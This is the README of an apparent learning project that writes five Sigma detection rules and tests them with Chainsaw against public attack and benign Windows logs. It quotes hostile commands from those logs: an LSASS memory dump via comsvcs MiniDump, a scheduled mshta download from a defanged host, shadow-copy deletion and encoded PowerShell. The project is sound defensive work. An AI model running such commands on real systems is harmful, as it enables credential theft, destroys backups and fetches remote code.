# Sigma Detection Rules — Small Test Lab

Five Sigma detection rules for common Windows attacker behaviors, each tested against **public attack logs** (where it should fire) and **clean Windows logs** (where it should stay quiet).

This is a small learning prototype, not a production detection set. Its purpose is to show the full loop a detection engineer follows: **write a rule → validate it → test it on real logs → measure → explain the results.**

---

## The basics

| Term | What it means |
|------|---------------|
| **Windows log** (`.evtx` file) | Windows keeps a diary of what happens on the computer: programs starting, logins, settings changing. Each diary entry is called an **event**. |
| **Sysmon** | A free Microsoft tool that makes the diary much more detailed. For example, it records the **exact command** used to start every program. |
| **Sigma rule** | An **alarm description** written in YAML, e.g. *"ring if a program starts with a command containing `comsvcs` and `MiniDump`"*. It is vendor-neutral, so the same rule can be converted into a Splunk, Elastic or other SIEM query. |
| **Chainsaw** | A free tool that **reads the diary files and checks the alarms against them**. In a real company a SIEM (such as Splunk) does this on live data. Chainsaw lets us test on saved files instead. |
| **Attack logs** | Diaries recorded on computers where researchers **simulated hackers**. Our alarms *should* ring here. |
| **Benign logs** | Diaries from a **normal, clean** computer. "Benign" means harmless. Our alarms should *not* ring here. |
| **False positive** | The alarm rings, but nothing bad happened. |

---

## The 5 rules

| # | Rule | What it detects | MITRE ATT&CK |
|---|------|-----------------|--------------|
| 1 | [LSASS dump via comsvcs](rules/1_lsass_dump_comsvcs.yml) | `rundll32 comsvcs.dll MiniDump` copying a program's memory to a file, used to steal passwords from LSASS | T1003.001 |
| 2 | [Scheduled task created](rules/2_scheduled_task_created.yml) | `schtasks.exe /create`, used to make a program run again automatically (persistence) | T1053.005 |
| 3 | [PowerShell encoded command](rules/3_powershell_encoded_command.yml) | `powershell.exe -enc ...`, a scrambled (Base64) command that hides what the script does | T1059.001 |
| 4 | [Shadow copies deleted](rules/4_shadow_copy_deletion.yml) | `vssadmin delete shadows`, which deletes Windows backups (a common ransomware step) | T1490 |
| 5 | [Security log cleared](rules/5_security_log_cleared.yml) | Windows Event ID 1102, "the Security log was cleared" (covering tracks) | T1070 |

**MITRE ATT&CK** is a public encyclopedia of attacker techniques, and each code (e.g. T1003.001) links to a page describing that technique.

---

## How it works

```mermaid
flowchart LR
    A[Sigma rule .yml] --> B[sigma check<br/>is the rule valid?]
    B --> C[Chainsaw hunt<br/>attack logs]
    B --> D[Chainsaw hunt<br/>benign logs]
    C --> E[test_rules.py<br/>prints results table]
    D --> E
```

[test_rules.py](test_rules.py) runs each rule through Chainsaw twice, once on the attack logs and once on the benign logs, and prints how many times each rule fired.

---

## How the code works

The project has two kinds of files: **rules** (YAML) and **one Python script**.

### A Sigma rule, explained ([rules/1_lsass_dump_comsvcs.yml](rules/1_lsass_dump_comsvcs.yml), shortened: description, references, author and date removed)

Every rule has the same 4 parts. Only parts 2 and 3 decide when the alarm rings.

```yaml
# Part 1 — LABEL (for humans)
title: LSASS Memory Dump via Comsvcs MiniDump   # name shown when the alarm rings
id: 0fb44415-5b67-4b9f-bc18-049c2e97a24c        # unique random serial number
status: experimental                            # new, not battle-tested
tags:
    - attack.credential-access                  # attack category: stealing passwords
    - attack.t1003.001                          # exact MITRE ATT&CK technique code

# Part 2 — WHERE to look
logsource:
    category: process_creation                  # only "a program started" events
    product: windows

# Part 3 — WHAT to look for
detection:
    selection:
        CommandLine|contains|all:               # the command must contain ALL of:
            - 'comsvcs'
            - 'MiniDump'
    condition: selection                        # ring when "selection" matches

# Part 4 — CONTEXT for the analyst
falsepositives:
    - Unlikely; legitimate admin use of comsvcs MiniDump is rare
level: high                                     # how serious it is
```

In one sentence: *"When a program starts, if its command contains both `comsvcs` and `MiniDump`, ring a high-severity alarm."*

Field modifiers used across the 5 rules:
- `|contains`: the text appears anywhere in the field
- `|contains|all`: **every** listed word must appear
- `|endswith`: the field ends with this text. For example, `Image|endswith: '\schtasks.exe'` means "the program that started is schtasks.exe".
- A plain list under `|contains` (as in rule 3) means **any one** of the words is enough.

### The test script, explained ([test_rules.py](test_rules.py))

The script is about 70 lines (with a comment on every step). It has 3 functions:

| Part | What it does |
|------|--------------|
| **Settings** (top of file) | Stores the locations of Chainsaw, the rules folder and the two log folders, so they are easy to change in one place. |
| `run_chainsaw(rule_path, logs_folder)` | Builds the Chainsaw command, runs it with `subprocess.run`, then opens the JSON file Chainsaw wrote and returns the list of detections. |
| `count_files(detections)` | Goes through the detections and counts how many **different** log files they came from. It uses a list to remember files it has already counted. |
| `main()` | Loops over every `.yml` file in `rules/`. For each rule it calls `run_chainsaw` on the attack logs and on the benign logs, then prints one row of the results table. |
| `if __name__ == "__main__":` | Runs `main()` only when you start the file directly with `python test_rules.py`. |

The command the script runs for each rule and each log folder:
```bash
chainsaw hunt <logs_folder> -s <rule.yml> --mapping sigma-event-logs-all.yml --json -q --skip-errors -o results/last_hunt.json
```
| Part | Meaning |
|------|---------|
| `hunt <logs_folder>` | Search through these log files |
| `-s <rule.yml>` | Using this Sigma rule |
| `--mapping ...yml` | A translation file telling Chainsaw how Sigma field names (like `CommandLine`) match the field names inside Windows logs |
| `--json` | Output results as JSON so Python can read them |
| `-q` | Quiet: don't print the banner |
| `--skip-errors` | Keep going if one log file is damaged |
| `-o results/last_hunt.json` | Save the results to this file |

Each detection in that JSON contains `document.path`, the log file it came from, which is how `count_files` works out the **ATTACK FILES** column.

---

## The test data

### Attack logs: [EVTX-ATTACK-SAMPLES](https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES)
- **278 `.evtx` files**, mostly recorded in 2019–2020. Each file is a short recording of one simulated attack, grouped into folders by attack category (Credential Access, Execution, Lateral Movement, ...).
- Most of the 278 files cover attacks our 5 rules are not designed for. Only the files listed under each rule below are relevant.

**Sample: one attack event** (the event caught by rule 1)
```
File:          Credential Access/sysmon_10_1_memdump_comsvcs_minidump.evtx
Time:          2019-08-30 12:54:08
Event:         Sysmon Event ID 1 = "a program started"
Program:       C:\Windows\System32\rundll32.exe
Command:       rundll32 C:\windows\system32\comsvcs.dll, MiniDump 4868 C:\Windows\System32\notepad.bin full
Started by:    C:\Windows\System32\wbem\WmiPrvSE.exe
```
In simple terms: *"use comsvcs.dll's MiniDump feature to copy the memory of program number 4868 (LSASS, which holds passwords) into a file disguised as `notepad.bin`."*

### Benign logs: [NextronSystems/evtx-baseline](https://github.com/NextronSystems/evtx-baseline), `win10-client` set
- **352 `.evtx` files** from one clean Windows 10 computer, covering about **26 hours** (7-8 February 2022) of normal use: browsing with Chrome, Edge and Opera, installing software (including Microsoft Office), and Windows updating itself.
- **784,156 events** in total, of which **2,215 are "program started" events**. That second number matters most here, because rules 1–4 only look at program starts.
- SigmaHQ, the main public Sigma rule project, uses this same dataset to check its own rules for false positives.

**Sample: one benign event** (a user opening Chrome)
```
File:          Microsoft-Windows-Sysmon%4Operational.evtx
Time:          2022-02-08 12:15:11
Event:         Sysmon Event ID 1 = "a program started"
Program:       C:\Program Files\Google\Chrome\Application\chrome.exe
Started by:    C:\Windows\explorer.exe   (i.e. the user clicked it)
```

---

## Results (measured on 2026-12-01)

```
RULE                                 ATTACK HITS   ATTACK FILES   BENIGN HITS
1_lsass_dump_comsvcs.yml             1             1              0
2_scheduled_task_created.yml         7             6              11
3_powershell_encoded_command.yml     1             1              0
4_shadow_copy_deletion.yml           1             1              0
5_security_log_cleared.yml           24            24             0
```

All 5 rules also pass `sigma check` (the official Sigma validator) with 0 errors and 0 issues.

### What the columns mean

Think of each rule as a smoke alarm being tested:

| Column | Question it answers | What we want |
|--------|---------------------|--------------|
| **ATTACK HITS** | How many times did the alarm ring on the **attack** logs? | More than 0 |
| **ATTACK FILES** | In how many **different attack files** did it ring? (One file can contain the same behavior twice, giving 2 hits but 1 file.) | More than 0 |
| **BENIGN HITS** | How many times did it ring on the **normal computer's** logs? | 0 |

### Rule by rule

**Rule 1: LSASS password dump**: `1 hit, 1 file, 0 benign` ✅
Caught the one attack file that contains this behavior (the sample shown above) and never fired on the normal computer.

**Rule 2: Scheduled task created**: `7 hits, 6 files, 11 benign` ⚠️ (catches attacks, but noisy)

It fired on these attack files:

| Attack file | What the attacker's task does |
|-------------|-------------------------------|
| `Execution/exec_persist_rundll32_mshta_scheduledtask...` | Every 60 minutes, runs `mshta.exe` to download a script from a website (`hotelesms[.]com`) |
| `Execution/sysmon_exec_from_vss_persistence.evtx` | Every minute, runs `svhost64.exe` (a fake name imitating the real `svchost.exe`) hidden inside a backup copy |
| `Privilege Escalation/sysmon_1_11_exec_as_system_via_schedtask.evtx` | A Python script creates a task named `elevator` to gain higher privileges |
| `AutomatedTestingTools/PanacheSysmon_vs_AtomicRedTeam01.evtx` | **2 test tasks** from the Atomic Red Team testing tool (hence 7 hits but 6 files) |
| `AutomatedTestingTools/panache_sysmon_vs_EDRTestingScript.evtx` | Runs `calc.exe` as SYSTEM whenever someone logs on (a test payload) |
| `AutomatedTestingTools/Malware/rundll32_cmd_schtask.evtx` | Real malware creating a task named `DataUsageHandlers` |

Attack sample:
```
schtasks.exe /Create /sc MINUTE /MO 60 /TN MSOFFICE_ /TR "mshta.exe https://hotelesms[.]com/Injection.txt" /F
```
Note the task is named `MSOFFICE_` to look like Microsoft Office.

**Why 11 benign hits?** On the normal computer, **10 of the 11** came from the Microsoft Office installer (`Integrator.exe` / `OfficeClickToRun.exe`) and 1 came from a media-codec updater. Creating scheduled tasks is something legitimate software does all the time.

Benign sample (a false positive):
```
Started by:  Integrator.exe   (Microsoft Office installer)
Command:     schtasks.exe /Create /tn "Microsoft\Office\OfficeTelemetryAgentLogOn2016" /XML "C:\ProgramData\Microsoft\ClickToRun\..."
```
The command looks very similar to the attack sample. Both are "schtasks /Create" with a task named after Office, so a simple rule can't tell them apart. To use this rule for real, it would need tuning (see "What I would do next").

**Rule 3: PowerShell encoded command**: `1 hit, 1 file, 0 benign` ✅
```
File:        Credential Access/discovery_sysmon_1_iis_pwd_and_config_discovery_appcmd.evtx
Started by:  C:\Windows\System32\inetsrv\w3wp.exe   (the IIS web server)
Command:     powershell.exe -nop -noni -enc JABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBl...
```
A **web server** launching hidden PowerShell is a strong sign that an attacker has a backdoor (web shell) on the server. The text after `-enc` is the real command, scrambled in Base64.

**Rule 4: Shadow copies deleted**: `1 hit, 1 file, 0 benign` ✅
```
File:      AutomatedTestingTools/PanacheSysmon_vs_AtomicRedTeam01.evtx
Command:   vssadmin.exe delete shadows /all /quiet
```
"Delete all Windows backups, without asking." Ransomware does this so victims can't restore their files.

**Rule 5: Security log cleared**: `24 hits, 24 files, 0 benign` ✅
```
File:      Discovery/discovery_bloodhound.evtx
Event:     Security Event ID 1102 = "the audit log was cleared"
Cleared by: EXAMPLE\Administrator
```
The number is high because **the researchers cleared the Security log before recording each of these 24 samples**, so each file begins with a real "log cleared" event. The rule is correctly detecting log clearing. It is *not* detecting the main attack in those files (BloodHound, Mimikatz, etc.).

### Summary
> **All 5 rules fired on the attack logs. 4 of them never fired on the normal computer. 1 (scheduled tasks) also fired 11 times on harmless Office installs, so it would need tuning before real use.**

---

## Things I learned while building it
- **Rule 5 first matched nothing.** Chainsaw's field mapping links Sigma's `service: security` to the `Microsoft-Windows-Security-Auditing` provider, but Event 1102 is written by `Microsoft-Windows-Eventlog`. I fixed it by matching on `Channel: Security` instead. The lesson is that a rule can be valid and still never fire because of how log sources are mapped.
- **ATT&CK tags change between versions.** `sigma check` loaded ATT&CK v20.1, which rejected the tags `attack.defense-evasion` and `attack.t1070.001` from older versions. Under v20.1, T1070 belongs to the `stealth` tactic.
- **A valid rule can still be a bad rule.** Rule 2 is correct Sigma and catches attacks, but on a normal machine it mostly flags legitimate software.

---

## Skills I practised

- **Detection engineering basics:** turning an attacker behavior into a written detection rule, and choosing what to match on (program name, command-line text, event ID).
- **Writing Sigma rules:** log sources, detection logic, field modifiers (`contains`, `all`, `endswith`), severity levels and ATT&CK tags.
- **MITRE ATT&CK:** mapping each rule to a technique (T1003.001, T1053.005, T1059.001, T1490, T1070) and finding out that tags must match the current ATT&CK version.
- **Reading Windows event logs:** what Sysmon Event ID 1 (program started) and Security Event ID 1102 (log cleared) record, and which fields matter: `Image`, `CommandLine`, `ParentImage`, `Channel`.
- **Testing detections:** running rules against attack data *and* normal data, and measuring both hits and false positives instead of only checking that a rule fires.
- **Analysing false positives:** tracing rule 2's 11 benign hits back to the Microsoft Office installer, and suggesting how to tune the rule.
- **Troubleshooting:** finding out why a valid rule (rule 5) matched nothing, which turned out to be a log-source mapping mismatch in Chainsaw.
- **Tools:** `sigma check` / `sigma convert` (pySigma), converting rules to Splunk SPL, Chainsaw, a Python virtual environment, and Git/GitHub.
- **Basic Python automation:** a short script that runs an external tool with `subprocess`, reads its JSON output and summarises the results.
- **Honest reporting:** documenting measured numbers only, along with the limitations of a small test set.

---

## Limitations
- Only 5 rules, and rules 1, 3 and 4 were each tested against **just one** matching attack sample, so these numbers do not prove the rules work in general.
- The benign set is **one Windows 10 machine over about 26 hours**. A real company network would generate far more varied normal activity, and likely more false positives.
- The rules match simple command-line text, so an attacker could avoid them by renaming tools or changing how they type the command.

No malware was run for this project. Only existing, publicly available log files were used.

---

## Sources and credits

All samples and tools are public. The log datasets are **not** copied into this repository. Download them from the original sources below.

### Log data
| Source | What I used it for | License |
|--------|--------------------|---------|
| [EVTX-ATTACK-SAMPLES](https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES) by sbousseaden | The 278 attack log files. Some of its files were themselves recorded while running the [Atomic Red Team](https://github.com/redcanaryco/atomic-red-team) test tool (the `AutomatedTestingTools/` folder). | GPL-3.0 |
| [evtx-baseline](https://github.com/NextronSystems/evtx-baseline) by Nextron Systems, release v0.8.5, file `win10-client.tgz` | The benign (normal Windows 10) log files | Apache-2.0 |

### Tools
| Source | What I used it for | License |
|--------|--------------------|---------|
| [Chainsaw](https://github.com/WithSecureOpenSource/chainsaw) by WithSecure, v2.18.1 | Running Sigma rules against `.evtx` log files | GPL-3.0 |
| [pySigma](https://github.com/SigmaHQ/pySigma) and [sigma-cli](https://github.com/SigmaHQ/sigma-cli) by SigmaHQ | Validating rules (`sigma check`) and converting them to Splunk (`sigma convert`) | LGPL-2.1 |
| [Sigma specification](https://github.com/SigmaHQ/sigma-specification) and [SigmaHQ rules](https://github.com/SigmaHQ/sigma) | Rule format and style reference | — |

### Technique references (MITRE ATT&CK)
- [T1003.001 — OS Credential Dumping: LSASS Memory](https://attack.mitre.org/techniques/T1003/001/) (rule 1)
- [T1053.005 — Scheduled Task/Job: Scheduled Task](https://attack.mitre.org/techniques/T1053/005/) (rule 2)
- [T1059.001 — Command and Scripting Interpreter: PowerShell](https://attack.mitre.org/techniques/T1059/001/) (rule 3)
- [T1490 — Inhibit System Recovery](https://attack.mitre.org/techniques/T1490/) (rule 4)
- [T1070 — Indicator Removal](https://attack.mitre.org/techniques/T1070/) (rule 5)

---

## Setup (macOS / Linux)
```bash
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt

# Chainsaw: download your platform's build from
# https://github.com/WithSecureOpenSource/chainsaw/releases into tools/chainsaw_app/
# Logs: download the two datasets above into data/attack_logs/ and data/benign_logs/

sigma check rules/          # validate the rules
python test_rules.py        # test them and print the results table (about 1 minute)
```

To see a rule as a Splunk search:
```bash
sigma convert -t splunk -p sysmon -p splunk_windows rules/1_lsass_dump_comsvcs.yml
# -> source="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 CommandLine="*comsvcs*" CommandLine="*MiniDump*"
```

---

## What I would do next
- Tune rule 2: ignore scheduled tasks created by known installers (e.g. Office's `OfficeClickToRun.exe`), or alert only on tasks that run programs from unusual folders such as `Temp`.
- Add more rules, and test each against more than one attack sample.
- Use an AI model to **draft** new rules from MITRE ATT&CK pages, using this same test setup to check every draft automatically before a human reviews it.
